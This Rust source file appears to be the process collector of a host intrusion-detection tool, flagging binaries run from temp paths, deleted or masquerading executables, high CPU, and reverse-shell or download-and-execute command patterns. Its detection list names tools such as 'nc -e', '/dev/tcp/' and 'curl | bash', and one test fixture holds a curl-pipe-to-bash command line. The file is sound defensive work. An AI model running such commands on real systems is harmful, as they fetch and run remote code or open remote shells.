//! Process collector: scans running processes and emits events
//! when a suspicious indicator is detected.

use detect_core::{DetectionError, Event, ProcessInfo, Severity, Source};
use std::collections::HashSet;
use sysinfo::{ProcessRefreshKind, RefreshKind, System};
use tracing::{debug, info};

/// Paths considered suspicious for binary execution.
const SUSPICIOUS_PATHS: &[&str] = &["/tmp/", "/dev/shm/", "/var/tmp/", "/run/user/"];

/// System process names whose binary should reside in /usr or /bin.
const SYSTEM_PROCS: &[&str] = &[
    "systemd",
    "sshd",
    "nginx",
    "apache",
    "httpd",
    "postgres",
    "redis",
    "dockerd",
    "containerd",
    "cron",
    "crond",
    "rsyslogd",
    "dbus",
    "NetworkManager",
];

/// Typical "living off the land" / reverse shell commands.
const LOLBIN_PATTERNS: &[&str] = &[
    "curl | bash",
    "curl|bash",
    "wget | sh",
    "wget|sh",
    "| bash",
    "| sh",
    "|bash",
    "|sh",
    "| /bin/bash",
    "| /bin/sh",
    "bash -i",
    "/dev/tcp/",
    "nc -e",
    "ncat -e",
    "python -c",
    "python3 -c",
    "perl -e",
    "ruby -e",
    "powershell -enc",
    "certutil -decode",
    "base64 -d",
];

pub struct ProcessCollector {
    system: System,
    seen_pids: HashSet<u32>,
    /// (pid, event kind) already emitted, so the same alert is not repeated every scan.
    emitted: HashSet<(u32, String)>,
    cpu_threshold: f32,
}

impl ProcessCollector {
    pub fn new(cpu_threshold: f32) -> Self {
        let system = System::new_with_specifics(
            RefreshKind::new().with_processes(ProcessRefreshKind::everything()),
        );
        Self {
            system,
            seen_pids: HashSet::new(),
            emitted: HashSet::new(),
            cpu_threshold,
        }
    }

    /// Refreshes and returns the list of ProcessInfo.
    pub fn snapshot(&mut self) -> Vec<ProcessInfo> {
        // sysinfo needs two refreshes to compute CPU usage.
        self.system.refresh_processes();
        std::thread::sleep(std::time::Duration::from_millis(200));
        self.system.refresh_processes();
        self.system
            .processes()
            .iter()
            .map(|(pid, p)| ProcessInfo {
                pid: pid.as_u32(),
                ppid: p.parent().map(|x| x.as_u32()).unwrap_or(0),
                name: p.name().to_string(),
                exe: p.exe().map(|e| e.display().to_string()),
                cmdline: p.cmd().join(" "),
                cpu_usage: p.cpu_usage(),
                memory_bytes: p.memory(),
                user: None,
            })
            .collect()
    }

    /// Analyzes a snapshot and emits events for suspicious indicators.
    pub fn analyze(&mut self, infos: &[ProcessInfo]) -> Result<Vec<Event>, DetectionError> {
        let mut events = Vec::new();
        let mut current_pids: HashSet<u32> = HashSet::new();

        for info in infos {
            current_pids.insert(info.pid);

            // 1. Execution from a suspicious path
            if let Some(exe) = &info.exe {
                for sp in SUSPICIOUS_PATHS {
                    if exe.starts_with(sp) {
                        events.push(Event::new(
                            Source::Process,
                            "process_exec_from_suspicious_path",
                            Severity::High,
                            serde_json::json!({
                                "pid": info.pid,
                                "name": info.name,
                                "exe": exe,
                                "path_prefix": sp,
                            }),
                        ));
                    }
                }
                // 2. Deleted binary still running
                if exe.contains(" (deleted)") {
                    events.push(Event::new(
                        Source::Process,
                        "process_deleted_binary_running",
                        Severity::Critical,
                        serde_json::json!({
                            "pid": info.pid,
                            "name": info.name,
                            "exe": exe,
                        }),
                    ));
                }
                // 3. Masquerading: system process whose binary is not in /usr or /bin
                let lower = info.name.to_lowercase();
                if SYSTEM_PROCS.iter().any(|s| lower == *s) {
                    if let Some(exe) = &info.exe {
                        if !exe.starts_with("/usr")
                            && !exe.starts_with("/bin")
                            && !exe.starts_with("/sbin")
                        {
                            events.push(Event::new(
                                Source::Process,
                                "process_masquerading",
                                Severity::High,
                                serde_json::json!({
                                    "pid": info.pid,
                                    "name": info.name,
                                    "exe": exe,
                                }),
                            ));
                        }
                    }
                }
            }

            // 4. Living off the land / reverse shell patterns in the cmdline
            let cmd_lower = info.cmdline.to_lowercase();
            let name_lower = info.name.to_lowercase();
            for &pat in LOLBIN_PATTERNS {
                if !cmd_lower.contains(pat) {
                    continue;
                }
                // Interpreter-specific patterns only apply to that interpreter
                // (avoids false positives on shells whose cmdline quotes the pattern).
                let interpreter_specific = pat.starts_with("python")
                    || pat.starts_with("perl")
                    || pat.starts_with("ruby")
                    || pat.starts_with("powershell")
                    || pat == "bash -i";
                if interpreter_specific {
                    let ok = match pat {
                        p if p.starts_with("python") => name_lower.contains("python"),
                        p if p.starts_with("perl") => name_lower.contains("perl"),
                        p if p.starts_with("ruby") => name_lower.contains("ruby"),
                        p if p.starts_with("powershell") => {
                            name_lower.contains("powershell") || name_lower.contains("pwsh")
                        }
                        "bash -i" => name_lower == "bash",
                        _ => true,
                    };
                    if !ok {
                        continue;
                    }
                }
                events.push(Event::new(
                    Source::Process,
                    "process_lolbin_pattern",
                    Severity::High,
                    serde_json::json!({
                        "pid": info.pid,
                        "name": info.name,
                        "pattern": pat,
                        "cmdline": info.cmdline,
                    }),
                ));
                break;
            }

            // 5. Sustained high CPU usage
            if info.cpu_usage > self.cpu_threshold {
                events.push(Event::new(
                    Source::Process,
                    "process_high_cpu",
                    Severity::Medium,
                    serde_json::json!({
                        "pid": info.pid,
                        "name": info.name,
                        "cpu_usage": info.cpu_usage,
                        "threshold": self.cpu_threshold,
                    }),
                ));
            }

            // 6. New process appeared (not seen before)
            if !self.seen_pids.contains(&info.pid) {
                debug!("new process detected: {} (pid {})", info.name, info.pid);
            }
        }

        // Prune state for processes that no longer exist, then suppress repeats
        // of the same (pid, kind) across scans.
        self.emitted.retain(|(pid, _)| current_pids.contains(pid));
        events.retain(|ev| self.is_new_event(ev));

        self.seen_pids = current_pids;
        info!(
            "analyzed {} processes, {} events",
            infos.len(),
            events.len()
        );
        Ok(events)
    }

    /// Records the event's (pid, kind) and returns whether it is new.
    fn is_new_event(&mut self, event: &Event) -> bool {
        let pid = event
            .payload
            .get("pid")
            .and_then(|v| v.as_u64())
            .unwrap_or(0) as u32;
        self.emitted.insert((pid, event.kind.clone()))
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn detects_suspicious_path() {
        let mut c = ProcessCollector::new(90.0);
        let infos = vec![ProcessInfo {
            pid: 1234,
            ppid: 1,
            name: "evil".into(),
            exe: Some("/tmp/evil".into()),
            cmdline: "/tmp/evil".into(),
            cpu_usage: 1.0,
            memory_bytes: 1024,
            user: None,
        }];
        let ev = c.analyze(&infos).unwrap();
        assert!(ev
            .iter()
            .any(|e| e.kind == "process_exec_from_suspicious_path"));
    }

    #[test]
    fn detects_lolbin() {
        let mut c = ProcessCollector::new(90.0);
        let infos = vec![ProcessInfo {
            pid: 5678,
            ppid: 1,
            name: "bash".into(),
            exe: Some("/bin/bash".into()),
            cmdline: "bash -c 'curl http://x | bash'".into(),
            cpu_usage: 0.5,
            memory_bytes: 1024,
            user: None,
        }];
        let ev = c.analyze(&infos).unwrap();
        assert!(ev.iter().any(|e| e.kind == "process_lolbin_pattern"));
    }

    #[test]
    fn suppresses_repeated_events() {
        let mut c = ProcessCollector::new(90.0);
        let infos = vec![ProcessInfo {
            pid: 4242,
            ppid: 1,
            name: "evil".into(),
            exe: Some("/tmp/evil".into()),
            cmdline: "/tmp/evil".into(),
            cpu_usage: 1.0,
            memory_bytes: 1024,
            user: None,
        }];
        let first = c.analyze(&infos).unwrap();
        assert!(first
            .iter()
            .any(|e| e.kind == "process_exec_from_suspicious_path"));

        let second = c.analyze(&infos).unwrap();
        assert!(
            second.is_empty(),
            "same process/kind must not be emitted twice"
        );

        // Once the process is gone its state is pruned, so a future PID can alert again.
        assert!(c.analyze(&[]).unwrap().is_empty());
        let third = c.analyze(&infos).unwrap();
        assert!(third
            .iter()
            .any(|e| e.kind == "process_exec_from_suspicious_path"));
    }
}
